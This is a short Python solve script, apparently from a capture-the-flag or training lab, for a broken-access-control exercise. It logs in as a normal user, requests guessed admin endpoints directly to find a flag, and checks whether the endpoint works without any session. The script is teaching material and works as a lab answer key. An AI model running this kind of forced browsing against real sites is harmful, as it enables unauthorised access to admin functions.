"""25 Broken access control: the admin link is hidden for normal users, but the endpoint
behind it only checks that you are logged in."""
import requests
from common import BASE, step, show, find_flag, done

s = requests.Session()
s.post(f"{BASE}/bac/register", data={"user": "player"})
step("Dashboard as a normal user (no admin link)")
show("dashboard", s.get(f"{BASE}/bac/dashboard").text)
flag = None
step("Guess admin paths (from JS, robots, naming patterns) and request them directly")
for p in ["/bac/admin", "/bac/admin/users", "/bac/admin/report"]:
    r = s.get(BASE + p)
    print(f"    {p:20} -> {r.status_code} {r.text.strip()[:80]}")
    if find_flag(r.text):
        flag = find_flag(r.text)
step("Same request without any session, to see what the server actually checks")
show("no session", requests.get(f"{BASE}/bac/admin/report").status_code)
done(flag)
